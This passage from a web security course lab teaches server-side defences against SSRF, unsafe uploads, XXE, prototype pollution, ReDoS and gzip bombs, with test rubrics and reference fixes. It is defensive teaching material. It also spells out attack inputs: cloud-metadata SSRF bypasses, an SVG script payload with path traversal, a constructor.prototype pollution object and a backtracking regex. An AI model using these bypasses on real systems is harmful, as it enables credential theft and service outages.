<p>Before writing a single line of defence, run the deliberately vulnerable starter file <code>chay/sec-6-5-lab/01-starter-lo-hong.mjs</code> to see every attack succeed on your own machine. Everything executes safely inside the local Node.js process with no network ports required, so it behaves identically on macOS, Windows, Linux, and CI runners.</p>

<pre><code class="language-bash">node chay/sec-6-5-lab/01-starter-lo-hong.mjs</code></pre>

<div class="out">=== LAB 6 STARTER — TAI HIEN 10 LO HONG CHUONG 6 TREN BAN LOI ===
[1] SSRF IP thap phan (2852039166): status=200, leaked=true
[2] SSRF qua 302 Open Redirect: status=200, finalUrl=http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-ec2
[3] Upload SVG + Path Traversal: status=200, savedPath=/var/www/public/uploads/../../public/evil.svg, CT=image/svg+xml
[4] Presign complete loi: claimedBy=attacker-eve, realOwner=student-bob | oversizeStillInBucket=true
[5] XXE (mo phong): status=200, leakedRoom=DB_PASS=demo_secret_123
[6] Prototype Pollution (V8 that): ({}).isAdmin=true (da don sach trong finally)
[7] ReDoS ^([a-zA-Z0-9]+)+$ voi 24 ky tu: ok=false, elapsedMs=686.05ms
[8] Gzip Bomb: 2068B -&gt; 2097152B | Pagination limit=999999 -&gt; returned=1500</div>

<p>Read each red flag in that real output carefully:</p>
<ul>
  <li><strong>Lines [1]–[2]:</strong> Converting <code>169.254.169.254</code> to decimal integer <code>2852039166</code> sailed straight past the string denylist and dumped cloud metadata credentials; a <code>302</code> redirect on an allowlisted host achieved the exact same leak.</li>
  <li><strong>Lines [3]–[4]:</strong> An SVG carrying <code>&lt;svg onload="alert(1)"/&gt;</code> escaped the upload directory via <code>../../</code> while keeping <code>image/svg+xml</code>; meanwhile <code>attacker-eve</code> claimed <code>student-bob</code>&apos;s thesis PDF key, and an 80 MB rejected video lingered inside the bucket permanently.</li>
  <li><strong>Lines [5]–[6]:</strong> An XML <code>ENTITY</code> declaration read a simulated secret file, and a real V8 <code>unsafeDeepMerge</code> flipped <code>({}).isAdmin</code> to <code>true</code> on every plain object in the entire process (cleaned up immediately in <code>finally</code>).</li>
  <li><strong>Lines [7]–[8]:</strong> Just 24 characters froze the single-threaded Event Loop for <strong>686.05 ms</strong> on <code>^([a-zA-Z0-9]+)+&#36;</code> (add 4 more <code>a</code>s and it jumps to over 10 seconds!); a tiny 2,068-byte gzip bomb expanded 1,014&times; to 2,097,152 bytes in RAM; and <code>limit=999999</code> dumped all 1,500 rooms in one shot.</li>
</ul>

<div class="callout ok">
  <p><strong>Quick syntax guide for JavaScript helpers used in this lab:</strong></p>
  <ul>
    <li><code>(((p[0] &lt;&lt; 24) &gt;&gt;&gt; 0) | ...) &gt;&gt;&gt; 0</code> converts an IPv4 address into an unsigned 32-bit integer. In JavaScript, bitwise shifts return <em>signed</em> 32-bit ints, so the zero-fill right shift <code>&gt;&gt;&gt; 0</code> turns negative numbers (like <code>192.x.x.x</code>) back into positive unsigned values for accurate CIDR bitmask comparison.</li>
    <li><code>buf.readUInt32BE(16)</code> reads 4 bytes starting at offset 16 as a Big-Endian unsigned 32-bit integer — exactly how the PNG <code>IHDR</code> chunk encodes image width (bytes 16–19) and height (bytes 20–23).</li>
    <li><code>Object.create(null)</code> builds a null-prototype dictionary with no inherited <code>__proto__</code> or <code>constructor</code> chain, while <code>Object.hasOwn(obj, key)</code> checks only direct properties without climbing up <code>Object.prototype</code>.</li>
  </ul>
</div>

<h3>Three-tier hints — read the next tier only when stuck</h3>
<p>Attempt <code>my-fix.mjs</code> on your own first using your notes from Lessons 6.1–6.4. Unlock each hint tier gradually if you hit a wall.</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">Tier 1 · Architecture</span>
    <span class="lz-t">Validate bytes and boundaries BEFORE parsing or fetching</span>
    <span class="lz-d">Order matters: check URL scheme/host/DNS <em>before</em> opening any socket; check file length, magic bytes, and PNG <code>IHDR</code> dimensions <em>before</em> decoding or storing; check XML DTDs, HMAC signatures, and JSON depth <em>before</em> calling parsers; check tag length <em>before</em> running regex.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Tier 2 · Hidden bypasses</span>
    <span class="lz-t">Close the four classic bypasses tests always target</span>
    <span class="lz-d">(1) For IPv6-mapped addresses, <code>new URL(&apos;https://[::ffff:169.254.169.254]&apos;).hostname</code> normalises into hex form <code>[::ffff:a9fe:a9fe]</code> — parse both dotted and hex forms plus NAT64 <code>64:ff9b::/96</code>. (2) Always block <code>constructor</code> and <code>prototype</code>, not just <code>__proto__</code>. (3) Check both MIME type <em>and</em> filename extension in <code>safePresignContentType</code>. (4) In <code>checkJsonDepthIterative</code>, ignore <code>{</code>/<code>[</code> inside quoted strings and handle escaped quotes <code>&#92;"</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Tier 3 · Stream &amp; timing precision</span>
    <span class="lz-t">Abort streams on data chunks and check byte length before timingSafeEqual</span>
    <span class="lz-d">In <code>gunzipBounded</code>, pipe <code>Readable.from([gzipBuf])</code> into <code>zlib.createGunzip()</code>, accumulate <code>total += chunk.length</code> on every <code>data</code> event, and call <code>input.destroy()</code> + <code>gunzip.destroy()</code> immediately when <code>total &gt; maxBytes</code>. In <code>timingSafeStringEqual</code>, check <code>bufA.length !== bufB.length</code> first so <code>crypto.timingSafeEqual</code> never throws <code>RangeError</code>.</span>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — Calling <code>dns.lookup()</code> first and then calling <code>fetch(rawUrl)</code> separately.</strong> That creates a classic Time-of-Check to Time-of-Use (TOCTOU) race called <strong>DNS Rebinding</strong>: an attacker&apos;s DNS server with <code>TTL=0</code> answers your check with a public IP (<code>93.184.216.34</code>) and answers <code>fetch()</code> milliseconds later with <code>127.0.0.1</code> or <code>169.254.169.254</code>. Always resolve once with <code>{ all: true }</code>, validate every returned IP, and pin the approved IP directly into the HTTP transport socket (via custom <code>lookup</code> in <code>node:http</code>/<code>undici</code>) while keeping the original <code>Host</code> header and TLS SNI.</p>
</div>

<h3>Grading Rubric (10 points total)</h3>
<p>Each row maps 1-to-1 to an automated test in <code>chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code>. To grade your own <code>my-fix.mjs</code>, edit the <code>import</code> statement at lines 8–21 of <code>03-bo-test-cham-diem.mjs</code> (specifically line 21):</p>

<pre><code class="language-javascript">// chay/sec-6-5-lab/03-bo-test-cham-diem.mjs (lines 8–21)
import {
  isBlockedIp,
  safeFetchPreview,
  detectRealFileType,
  safePresignContentType,
  createHardenedStorage,
  parseScheduleXmlSafe,
  safeDeepMerge,
  signStatePayload,
  verifySignedState,
  validateTagSafe,
  ingestJsonPayloadSafe,
  listRoomsSafe,
} from &apos;./my-fix.mjs&apos;; // switch from &apos;./02-loi-giai-va-chuan.mjs&apos;</code></pre>

<p>Then execute <code>node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code> using Node.js&apos;s built-in test runner. Every <code>✔</code> line is a passing test (with execution time in milliseconds), <code>✖</code> flags a failed assertion with a diff, and the trailing <code>ℹ</code> lines summarise <code>tests</code>, <code>pass</code>, and <code>fail</code>. Aim for a clean <strong>10/10</strong>.</p>

<table>
  <thead>
    <tr><th>Test</th><th>Pillar &amp; Lesson</th><th>Verification criteria</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td>#1</td><td>SSRF · 6.1</td><td>Rejects non-<code>https:</code> schemes, unallowlisted hosts, direct/decimal/shorthand/IPv4-mapped IPv6 encodings; <code>isBlockedIp</code> blocks loopback, RFC 1918, CGNAT, IMDS, ULA, link-local &amp; NAT64.</td><td>1.0</td></tr>
    <tr><td>#2</td><td>SSRF · 6.1</td><td>Blocks HTTP <code>302</code> open redirect from allowlisted host, rejects multi-record DNS containing any private IP, and pins validated IP so DNS rebinding fails; legitimate URL passes <code>200</code>.</td><td>1.0</td></tr>
    <tr><td>#3</td><td>Upload · 6.2</td><td>Verifies PNG/JPEG/PDF magic bytes, rejects disguised SVG/HTML and ZIP archives (<code>415 ARCHIVE_NOT_ALLOWED</code>), and strips <code>../../</code> &amp; Unicode RTL into server-generated UUID keys.</td><td>1.0</td></tr>
    <tr><td>#4</td><td>Upload · 6.2</td><td>Blocks 20000&times;20000 PNG pixel bomb (<code>413 PIXEL_FLOOD_BLOCKED</code>), returns <code>nosniff</code> + <code>attachment</code>, and downgrades active HTML/SVG/JS/XML types in <code>safePresignContentType</code>.</td><td>1.0</td></tr>
    <tr><td>#5</td><td>Upload · 6.2</td><td>Presign <code>/complete</code> enforces key ownership (<code>403 KEY_NOT_OWNED</code>) and deletes oversized objects immediately (<code>413</code>, <code>deletedOrphan: true</code>).</td><td>1.0</td></tr>
    <tr><td>#6</td><td>Parsing · 6.3</td><td>Rejects XXE (<code>file://</code>) and XML Bomb (<code>DOCTYPE</code>/<code>ENTITY</code>) with <code>400 ERR_XML_DTD_FORBIDDEN</code> while parsing clean <code>&lt;schedule&gt;&lt;room&gt;</code> XML.</td><td>1.0</td></tr>
    <tr><td>#7</td><td>Parsing · 6.3</td><td>Blocks both <code>__proto__</code> and <code>constructor.prototype</code> in <code>safeDeepMerge</code> (leaving <code>({}).isAdmin === undefined</code>), uses <code>Object.create(null)</code>, and rejects tampered HMAC state tokens.</td><td>1.0</td></tr>
    <tr><td>#8</td><td>DoS · 6.4</td><td>Enforces tag length limit (&le; 64) and linear-time regex so adversarial <code>&apos;a&apos;.repeat(35) + &apos;!&apos;</code> completes in under 5 ms.</td><td>1.0</td></tr>
    <tr><td>#9</td><td>DoS · 6.4</td><td>Aborts 2 MB gzip bomb early at 16 KB (<code>413 ERR_DECOMPRESSED_TOO_LARGE</code>) and rejects 200-level nested JSON iteratively before <code>JSON.parse</code> (<code>400 ERR_JSON_TOO_DEEP</code>).</td><td>1.0</td></tr>
    <tr><td>#10</td><td>DoS · 6.4</td><td>Clamps <code>limit=999999</code> down to <code>50</code>, rejects &gt; 20 filter tags (<code>400</code>), and filters using a <code>Set</code> (<code>O(n+m)</code>).</td><td>1.0</td></tr>
    <tr><td colspan="3"><strong>Total</strong></td><td><strong>10.0</strong></td></tr>
  </tbody>
</table>

<h3>Over in Spring Boot / Java: equivalent 4-pillar server-side ingestion defences</h3>
<p>If your team builds LabFlow in Spring Boot 3 / Java, the exact same four server-side risks exist — and Spring/JDK give you dedicated configuration switches for each. Notice three Java-specific nuances covered in Lessons 6.1–6.4: (1) JDK <code>HttpClient</code> with <code>Redirect.NEVER</code> blocks redirects and lets you pre-check IP ranges, but it still re-resolves DNS internally unless routed through an egress proxy; (2) <code>server.tomcat.max-http-form-post-size</code> only limits <code>application/x-www-form-urlencoded</code> forms — <strong>not</strong> JSON <code>@RequestBody</code> — so you enforce JSON size via a <code>OncePerRequestFilter</code>; and (3) Spring Boot 3.0.x still shipped SnakeYAML 1.33, whereas 3.1+ upgraded to 2.x, yet explicitly passing <code>SafeConstructor</code> remains best practice for untrusted YAML (the snippet below is illustrative and does not run inside this Node.js lab):</p>

<pre><code class="language-java">// Illustrative Spring Boot 3 / Java equivalents for Chapter 6 (not executed in this Node.js lab)
// 1. SSRF (6.1): disable redirects + check private/CGNAT/link-local/ULA/NAT64 (not just isSiteLocalAddress)
// Note: JDK HttpClient re-resolves DNS internally; for full DNS-rebinding defence, route via an egress proxy.
HttpClient safeHttp = HttpClient.newBuilder()
    .followRedirects(HttpClient.Redirect.NEVER)
    .connectTimeout(Duration.ofSeconds(3))
    .build();

// 2. Safe Upload (6.2): inspect magic bytes from InputStream, ignore client filename, force attachment + nosniff
@PostMapping("/api/uploads")
public ResponseEntity&lt;Map&lt;String, String&gt;&gt; upload(@RequestParam("file") MultipartFile file) throws IOException {
    byte[] head = file.getInputStream().readNBytes(24);
    if (!isValidPngOrPdfMagic(head)) {
        return ResponseEntity.status(415).body(Map.of("error", "UNSUPPORTED_MAGIC_BYTES"));
    }
    String safeKey = "uploads/" + UUID.randomUUID() + ".png";
    // Store in R2/S3 bucket; when serving, send X-Content-Type-Options: nosniff &amp; ContentDisposition.attachment()
    return ResponseEntity.status(201).body(Map.of("objectKey", safeKey));
}

// 3. Safe XML, YAML &amp; JSON Depth (6.3 &amp; 6.4): disable DOCTYPE, use SafeConstructor, cap Jackson nesting depth
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);

Yaml safeYaml = new Yaml(new SafeConstructor(new LoaderOptions()));

@Bean
Jackson2ObjectMapperBuilderCustomizer strictJsonLimits() {
    return builder -&gt; builder.postConfigurer(mapper -&gt;
        mapper.getFactory().setStreamReadConstraints(
            StreamReadConstraints.builder().maxNestingDepth(16).maxStringLength(16_384).build()
        )
    );
}

// 4. DoS &amp; Pagination (6.4): possessive quantifier ++ prevents regex backtracking in Java; cap Pageable size
// application.properties: spring.data.web.pageable.max-page-size=50
private static final Pattern SAFE_TAG = Pattern.compile("^[a-zA-Z0-9]++(?:-[a-zA-Z0-9]++)*$");</code></pre>

<div class="callout ok">
  <p><strong>Java syntax quick note:</strong> <code>@Bean</code> registers a Spring-managed component; <code>Jackson2ObjectMapperBuilderCustomizer</code> hooks into Spring Boot&apos;s default JSON parser without replacing it; and Java&apos;s possessive quantifier <code>++</code> tells the regex engine &ldquo;never backtrack out of this match&rdquo; — a feature Java supports natively while JavaScript does not.</p>
</div>

<h3>Real-world lens: actual incidents, &ldquo;what if…&rdquo;, company workflow &amp; interviews</h3>
<p>Every single test in this lab traces directly back to documented real-world breaches and outages studied in Lessons 6.1–6.4:</p>
<ul>
  <li><strong>SSRF (Lesson 6.1):</strong> In <strong>Capital One (2019)</strong>, SSRF through a misconfigured WAF running on AWS EC2 let an attacker query EC2 IMDSv1 (<code>169.254.169.254</code>) and steal temporary IAM credentials for an over-privileged S3 role (prompting AWS to launch session-based IMDSv2 in November 2019). In <strong>Microsoft Exchange ProxyLogon (2021)</strong>, pre-authentication SSRF (<code>CVE-2021-26855</code>) chained with arbitrary file write (<code>CVE-2021-27065</code>) led to remote code execution across self-hosted mail servers worldwide. Under <strong>OWASP Top 10:2025</strong>, SSRF is merged into <strong>A01:2025 Broken Access Control</strong> (previously <strong>A10:2021</strong>).</li>
  <li><strong>Unsafe file uploads (Lesson 6.2):</strong> <strong>WP File Manager (2020 — <code>CVE-2020-25213</code>)</strong> allowed unauthenticated PHP uploads directly into the webroot for instant RCE; <strong>GitLab + ExifTool (2021 — <code>CVE-2021-22205</code> &amp; <code>CVE-2021-22204</code>)</strong> achieved RCE simply by parsing attacker-supplied image metadata; and <strong>Zip Slip (2018 — <code>CWE-22</code>)</strong> broke archive extraction libraries across Java, Node.js, Python, and Go via <code>../../</code> paths inside <code>.zip</code> entries.</li>
  <li><strong>Dangerous parsing (Lesson 6.3):</strong> <strong>Apache Struts 2 REST (2017 — <code>CVE-2017-9805</code>)</strong> achieved unauthenticated RCE through unrestricted XStream XML deserialisation; <strong>Lodash <code>defaultsDeep</code> (2019 — <code>CVE-2019-10744</code>, fixed in 4.17.12)</strong> suffered Prototype Pollution via <code>constructor.prototype</code>; <strong>Kibana Timelion (2019 — <code>CVE-2019-7609</code>)</strong> turned Prototype Pollution into RCE via <code>child_process</code> <code>env</code>/<code>shell</code> gadgets; and <strong>SnakeYAML (<code>CVE-2022-1471</code>)</strong> instantiated arbitrary Java classes from YAML tags.</li>
  <li><strong>Self-inflicted DoS (Lesson 6.4):</strong> A single backtracking WAF regex knocked <strong>Cloudflare</strong> offline globally for roughly 27 minutes on <strong>2 July 2019</strong>; a whitespace-trimming regex took <strong>Stack Overflow</strong> down for roughly 34 minutes on <strong>20 July 2016</strong>; popular npm packages like <code>semver</code> (<code>CVE-2022-25883</code>) needed ReDoS patches; and David Fifield&apos;s non-recursive <code>zbsm.zip</code> (2019) proved ~42 KB of compressed data can expand to ~5.5 GB.</li>
</ul>

<div class="note-ct">
  <p><strong>Lessons from a real student production project:</strong> Two real findings recorded in the internal bug log of a live student web app tie straight into this lab. First (<strong>14/11/2026</strong> — caught during a MinIO lab audit with no signs of production exploitation): two R2 presigned upload flows signed client-declared <code>Content-Type</code> values verbatim (letting HTML/SVG/JS land on the media bucket as active types), the <code>/complete</code> endpoint accepted keys owned by other users (letting an expiry cron delete someone else&apos;s object), and rejected oversized files remained orphaned in the bucket forever. The fix centralised <code>safePresignContentType()</code> (downgrading HTML/SVG/JS/XML by MIME or extension to <code>application/octet-stream</code>), added <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>), deleted oversized objects right inside <code>/complete</code>, and verified ownership in the cleanup cron — the exact logic tested in Test #4 and Test #5! Second (<strong>02/07/2026</strong> &amp; <strong>15/11/2026</strong>): moving third-party API calls to a backend proxy requires hardcoding the upstream base URL instead of accepting arbitrary client URLs, and any internal secret/HMAC comparison must use <code>crypto.timingSafeEqual</code> (checking byte length first) rather than <code>===</code>.</p>
</div>

<p><strong>Three &ldquo;what if…&rdquo; scenarios you will meet on real projects:</strong></p>
<ul>
  <li><strong>What if your app genuinely needs to fetch arbitrary public websites (like a social link preview) and cannot use a fixed host allowlist?</strong> You still keep every other layer: allow only <code>http:</code>/<code>https:</code> on ports <code>80</code>/<code>443</code>, resolve DNS with <code>{ all: true }</code>, reject every private/reserved/link-local/CGNAT/ULA/NAT64 IP, pin the validated IP to the socket, disable redirects (or re-validate every single hop up to a tiny cap), enforce strict timeouts and response byte limits, and route outbound preview traffic through a dedicated egress proxy isolated from your VPC and cloud metadata service.</li>
  <li><strong>What if a lecturer insists on uploading <code>.docx</code> or <code>.xlsx</code> files (which are actually ZIP archives containing XML)?</strong> Never let generic upload endpoints accept ZIP/XML silently. Put office documents on a separate route that checks magic bytes + size, extracts entries only with path-normalisation checks (preventing Zip Slip), disables DTD/XXE on any XML parser inspecting the archive, stores originals on an isolated cookie-less object storage domain, and serves them with <code>Content-Disposition: attachment</code> + <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>What if you need a complex regex that is hard to prove linear by hand?</strong> Enforce a tight input length cap first, test it against ReDoS checkers (such as <code>recheck</code> or Semgrep rules), or run it with a linear-time engine (such as Google RE2 via the <code>re2</code> npm package, noting RE2 omits backreferences and lookarounds) rather than trusting V8&apos;s backtracking engine on untrusted strings.</li>
</ul>

<table>
  <thead>
    <tr><th>Patch many beginners think is enough (still vulnerable)</th><th>Why it still breaks</th><th>Production-grade fix</th></tr>
  </thead>
  <tbody>
    <tr><td>Blocking <code>127.0.0.1</code> and <code>169.254.169.254</code> by string matching</td><td>Bypassed by decimal <code>2852039166</code>, shorthand <code>127.1</code>, IPv6 <code>[::ffff:169.254.169.254]</code>, <code>302</code> redirects, and DNS rebinding</td><td>Strict host allowlist + parse URL + check all DNS records against full CIDR blocklist + pin IP + disable redirects</td></tr>
    <tr><td>Checking only <code>file-type</code> / magic bytes on uploaded images</td><td>Polyglot files (valid PNG header + embedded HTML/script) and 20000&times;20000 PNG pixel bombs still slip through</td><td>Check magic bytes + pixel dimensions + re-encode images (Sharp) + UUID keys on isolated cookie-less R2/S3 domain + <code>nosniff</code></td></tr>
    <tr><td>Blocking only <code>__proto__</code> inside recursive merge</td><td>Bypassed immediately via <code>{&quot;constructor&quot;:{&quot;prototype&quot;:{&quot;isAdmin&quot;:true}}}</code> (just like Lodash <code>CVE-2019-10744</code>)</td><td>Reject <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> at every depth, use <code>Object.create(null)</code>, or validate strict Zod schemas</td></tr>
    <tr><td>Wrapping a slow regex in <code>Promise.race</code> + <code>setTimeout</code></td><td>Synchronous regex matching blocks the single Node.js Event Loop thread, so the timeout callback cannot even fire until the regex finishes</td><td>Use linear-time regex + strict input length cap, or RE2 / isolated Worker thread with <code>terminate()</code></td></tr>
    <tr><td>Checking only <code>Content-Length</code> header for payload size</td><td>Bypassed by <code>Transfer-Encoding: chunked</code> (no <code>Content-Length</code>) and <code>Content-Encoding: gzip</code> (2 KB compressed expands to 2 MB+)</td><td>Count actual bytes on the incoming stream and after decompression; abort early with <code>413</code></td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — Relying on <code>setTimeout</code> / <code>Promise.race</code> to stop ReDoS, or checking only <code>Content-Length</code> to stop giant payloads.</strong> Because JavaScript executes regex matching synchronously on the main Event Loop thread, a <code>setTimeout</code> callback sits frozen in the timer queue until the catastrophic backtracking finishes — it never cancels the regex. Likewise, checking <code>req.headers[&apos;content-length&apos;]</code> fails completely against <code>Transfer-Encoding: chunked</code> and <code>Content-Encoding: gzip</code> bombs. Always bound regex complexity + input length upfront, and count actual streamed bytes both before and after gunzip.</p>
</div>

<h4>How companies handle this in production</h4>
<ol>
  <li><strong>Centralise dangerous sinks behind safe wrappers:</strong> Teams ban raw <code>fetch(userUrl)</code>, raw <code>multer</code>-to-disk, raw <code>Object.assign</code>/deep-merge on untrusted JSON, and unbounded <code>express.json({ limit: &apos;50mb&apos; })</code> in PR reviews — enforcing shared helpers like <code>safeFetch()</code>, <code>safePresignContentType()</code>, and strict Zod schemas via ESLint/Semgrep rules (<a href="/courses/devsecops">DevSecOps course</a>).</li>
  <li><strong>Defence in depth across infrastructure + app:</strong> Nginx enforces <code>client_max_body_size</code> and header/body timeouts (<a href="/courses/nginx">Nginx course</a>); cloud instances enforce AWS IMDSv2 with <code>HttpPutResponseHopLimit=1</code> and egress firewall rules (<a href="/courses/cloud-aws">Cloud Fundamentals (AWS)</a>); user uploads live on a separate cookie-less object storage domain (<a href="/courses/object-storage">Object Storage (Cloudflare R2)</a>).</li>
  <li><strong>Automated regression tests in CI:</strong> Every Chapter 6 bug class is locked down by fast unit/integration tests (like <code>03-bo-test-cham-diem.mjs</code>) that verify SSRF bypasses, magic bytes, presign key ownership, XXE/prototype pollution, ReDoS timing, gzip bombs, and pagination caps on every Pull Request (<a href="/courses/testing">Testing course</a>; and within this Web Security course, <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Lesson 10.1 — Security checklist</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Lesson 11.3 — Regression tests</a>).</li>
</ol>

<h4>What interviewers will ask</h4>
<ul>
  <li><strong>Question 1: &ldquo;We already validated the URL with <code>dns.lookup()</code> and checked it isn&apos;t in <code>127.0.0.0/8</code> or <code>169.254.0.0/16</code> before calling <code>fetch(url)</code>. How can an attacker still pull off SSRF?&rdquo;</strong><br><em>Short answer:</em> Three ways: (1) <strong>DNS rebinding (TOCTOU)</strong> — the attacker&apos;s DNS returns a public IP during validation and flips to <code>169.254.169.254</code> when <code>fetch</code> re-resolves; (2) <strong>HTTP <code>302</code> redirect</strong> — the allowlisted host redirects to an internal IP if redirects aren&apos;t disabled/re-validated; and (3) <strong>missed IP ranges</strong> — forgetting <code>{ all: true }</code>, IPv6-mapped addresses (<code>::ffff:169.254.169.254</code>), CGNAT (<code>100.64.0.0/10</code>), or ULA (<code>fc00::/7</code>). Fix by pinning the validated IP directly into the socket and turning off automatic redirects.</li>
  <li><strong>Question 2: &ldquo;Why isn&apos;t checking file extensions and <code>Content-Type</code> (or even magic bytes alone) enough for an avatar upload feature?&rdquo;</strong><br><em>Short answer:</em> Extensions and <code>Content-Type</code> are client-controlled text; SVG is XML that executes JavaScript if served inline on the app&apos;s origin; and magic bytes alone do not catch polyglot payloads, EXIF GPS leaks, or PNG/JPEG pixel-flood decompression bombs. Production pipelines validate magic bytes + pixel bounds, re-encode images (stripping metadata/payloads), store under server-generated UUID keys on a separate cookie-less object storage domain, and enforce ownership + orphan cleanup on presigned <code>/complete</code> flows.</li>
  <li><strong>Question 3: &ldquo;How can a single 30-byte HTTP request take down a Node.js API even behind a standard IP rate limiter?&rdquo;</strong><br><em>Short answer:</em> Through application-layer asymmetric DoS — specifically <strong>ReDoS</strong> (catastrophic regex backtracking locking the single Event Loop thread for seconds per request), a tiny <strong>gzip decompression bomb</strong> blowing up heap RAM, or <strong>extremely deeply nested JSON</strong> overflowing the call stack in downstream recursive handlers after <code>JSON.parse</code> (such as deep-merge, schema validators, or cloners — or in recursive parsers like older Jackson) and triggering <code>RangeError</code>/heavy RAM usage. Even 1 request per second bypasses an IP rate limiter and stalls every other user; you must eliminate backtracking regexes, cap input/decompressed stream bytes, bound JSON depth before parsing, and clamp pagination limits.</li>
</ul>

<h3>✅ Reference solution (read only after trying yourself)</h3>
<p>Open <code>chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs</code> only after attempting <code>my-fix.mjs</code>. Here is the structural map of the reference solution:</p>
<ul>
  <li><strong>Pillar 1 (<code>isBlockedIp</code> &amp; <code>safeFetchPreview</code>):</strong> Converts IPv4 to unsigned 32-bit integers via <code>&gt;&gt;&gt; 0</code> against 11 blocked CIDRs, unpacks IPv4-mapped IPv6 (both dotted and hex) plus NAT64, enforces exact host allowlist, checks all DNS records, pins <code>ips[0]</code> into <code>transport</code>, and refuses <code>3xx</code> redirects.</li>
  <li><strong>Pillar 2 (<code>detectRealFileType</code>, <code>safePresignContentType</code>, <code>createHardenedStorage</code>):</strong> Inspects binary magic bytes, detects ZIP to reject cleanly, reads PNG <code>IHDR</code> width/height via <code>readUInt32BE</code>, generates UUID keys ignoring client filenames, downgrades active HTML/SVG/JS/XML types, checks <code>uploads/&lt;callerId&gt;/</code> ownership on <code>/complete</code>, and deletes oversized objects immediately.</li>
  <li><strong>Pillar 3 (<code>parseScheduleXmlSafe</code>, <code>safeDeepMerge</code>, <code>verifySignedState</code>):</strong> Rejects <code>DOCTYPE</code>/<code>ENTITY</code> upfront, blocks <code>__proto__</code>/<code>constructor</code>/<code>prototype</code> with <code>Object.create(null)</code>, and checks HMAC-SHA256 in constant time with <code>crypto.timingSafeEqual</code> before <code>JSON.parse</code>.</li>
  <li><strong>Pillar 4 (<code>validateTagSafe</code>, <code>checkJsonDepthIterative</code>, <code>gunzipBounded</code>, <code>listRoomsSafe</code>):</strong> Linear regex + 64-char cap, streaming gunzip cutoff at 16 KB, non-recursive JSON depth scanner respecting quoted strings, pagination clamp <code>[1..50]</code>, and <code>Set</code> lookup.</li>
</ul>

<pre><code class="language-javascript">// Exact excerpts from chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs (runs for real on your machine)
export function gunzipBounded(gzipBuf, maxBytes = MAX_JSON_BYTES) {
  return new Promise((resolve, reject) =&gt; {
    const input = Readable.from([gzipBuf]);
    const gunzip = zlib.createGunzip();
    const chunks = [];
    let total = 0;
    let settled = false;

    const fail = (err) =&gt; {
      if (settled) return;
      settled = true;
      input.destroy();
      gunzip.destroy();
      reject(err);
    };

    gunzip.on(&apos;data&apos;, (chunk) =&gt; {
      total += chunk.length;
      if (total &gt; maxBytes) {
        fail(new Error(&apos;ERR_DECOMPRESSED_TOO_LARGE&apos;));
        return;
      }
      chunks.push(chunk);
    });
    gunzip.on(&apos;error&apos;, fail);
    gunzip.on(&apos;end&apos;, () =&gt; {
      if (settled) return;
      settled = true;
      resolve(Buffer.concat(chunks));
    });

    input.pipe(gunzip);
  });
}</code></pre>

<p>Run the reference solution quick-check directly to confirm all 4 pillars block every attack vector while keeping legitimate traffic fast and clean:</p>

<pre><code class="language-bash">node chay/sec-6-5-lab/02-loi-giai-va-chuan.mjs</code></pre>

<div class="out">=== LAB 6 LOI GIAI CHUAN — KIEM CHUNG NHANH ===
SSRF: decimal=403/SSRF_DIRECT_IP_FORBIDDEN | allowlist=200/ok-via-93.184.216.34
Upload: svg=415/UNSUPPORTED_MAGIC_BYTES | keyNotOwned=403/KEY_NOT_OWNED | orphanDeleted=true
Parsing: xxe=400/ERR_XML_DTD_FORBIDDEN | proto=ERR_PROTOTYPE_POLLUTION_BLOCKED | polluted=undefined
DoS: redosOk=false (0.04ms) | gzipBomb=413/ERR_DECOMPRESSED_TOO_LARGE</div>

<p>Next, run the automated 10-point grading suite against the reference solution (or against your own <code>my-fix.mjs</code> after updating line 21 of <code>03-bo-test-cham-diem.mjs</code>):</p>

<pre><code class="language-bash">node --test chay/sec-6-5-lab/03-bo-test-cham-diem.mjs</code></pre>

<div class="out">✔ Test #1 (1.0d) — Chan giao thuc la, IP noi bo/metadata/CGNAT/ULA/IPv6-mapped &amp; IP bien the (6.5605ms)
✔ Test #2 (1.0d) — Chan 302 Open Redirect, kiem DNS all:true, ghim IP chong DNS Rebinding (5.66ms)
✔ Test #3 (1.0d) — Kiem Magic Bytes that, chan SVG/HTML/ZIP gia dang &amp; loai bo Path Traversal bang UUID key (8.405458ms)
✔ Test #4 (1.0d) — Chan bom diem anh PNG (Pixel Flood), kiem byte thuc &amp; ha kieu chu dong trong presign (0.514875ms)
✔ Test #5 (1.0d) — Presign /complete kiem chu so huu (403 KEY_NOT_OWNED) va xoa ngay object qua co (0.13875ms)
✔ Test #6 (1.0d) — Chan XXE &amp; XML Bomb (DOCTYPE/ENTITY) va phan tich sach XML lich phong hop le (0.168167ms)
✔ Test #7 (1.0d) — Chan Prototype Pollution (__proto__ &amp; constructor.prototype) va xac minh trang thai ky HMAC (27.546083ms)
✔ Test #8 (1.0d) — Chan ReDoS bang regex tuyen tinh + tran do dai (xu ly nhanh &lt; 5ms) (1.113125ms)
✔ Test #9 (1.0d) — Ngat som bom giai nen Gzip (413) &amp; chan JSON long sau khong de quy (400) (15.17825ms)
✔ Test #10 (1.0d) — Kep tran phan trang [1..50], chan mang loc qua lon &amp; tra cuu Set O(n+m) (0.655208ms)
ℹ tests 10
ℹ suites 0
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 233.352167</div>

<h3>🚀 Stretch challenges (for learners going deeper)</h3>
<ol>
